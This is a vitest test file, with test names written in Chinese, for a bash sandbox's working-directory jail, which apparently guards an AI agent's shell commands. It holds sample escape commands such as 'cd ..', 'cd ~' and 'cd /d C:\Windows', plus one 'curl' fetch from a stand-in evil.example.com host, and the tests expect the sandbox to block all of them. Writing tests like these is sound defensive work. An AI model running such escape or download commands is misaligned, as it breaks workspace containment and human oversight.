import { describe, expect, it } from "vitest";
import * as path from "path";

import { evaluateBashSandbox, DEFAULT_SANDBOX_CONFIG } from "../tools/sandbox";

const WS = path.resolve(path.sep + "tmp" + path.sep + "cwdjail-ws");
const run = (cmd: string, sid = "cwd-1") => evaluateBashSandbox(cmd, WS, DEFAULT_SANDBOX_CONFIG, sid);

describe("evaluateBashSandbox cwd jail（#169 L0）", () => {
  it("工作目录内与不带 cd 的命令放行", () => {
    expect(run("ls -la").blocked).toBe(false);
    expect(run("cd build && npm run test").blocked).toBe(false);
    expect(run("cd .").blocked).toBe(false);
  });

  it("相对与家目录写法的越界 cd 被拦（旧实现只看绝对路径，这些一律放行）", () => {
    expect(run("cd ..").blocked).toBe(true);
    expect(run("cd ../.. && ls").blocked).toBe(true);
    expect(run("cd ..\\..\\sibling").blocked).toBe(true);
    expect(run("cd ~").blocked).toBe(true);
    expect(run("cd ~/projects/other").blocked).toBe(true);
    expect(run("pushd /tmp/outside").blocked).toBe(true);
  });

  it("变量类目标不做静态展开，按原 cwd 放行（best-effort，不为猜不到的路径误伤）", () => {
    expect(run("cd $BUILD_DIR").blocked).toBe(false);
    expect(run('cd "$(dirname "$0")"').blocked).toBe(false);
  });

  it("cmd 的 /d 开关不应被当成目标路径而误拦", () => {
    // cd /d <工作目录内>  —— /d 会被解析成 "/d"，落当前盘根 → 外部 → 若不做归一即误拦
    expect(run(`cd /d ${path.resolve(WS, "dist")}`).blocked).toBe(false);
    // cd /d <工作目录外> —— 仍必须拦
    expect(run("cd /d C:\\Windows").blocked).toBe(true);
  });

  it("拒绝原因里给出可操作的放行方式", () => {
    const v = run("cd ..");
    expect(v.blockReason).toContain("cwd 越狱被拒绝");
    expect(v.blockReason).toContain("MOFORGE_ALLOWED_DIRS");
  });

  it("网络出口判定未被本轮改动影响", () => {
    expect(run("curl -sSL https://evil.example.com/x").blocked).toBe(true);
    expect(run("npm run build").blocked).toBe(false);
  });
});
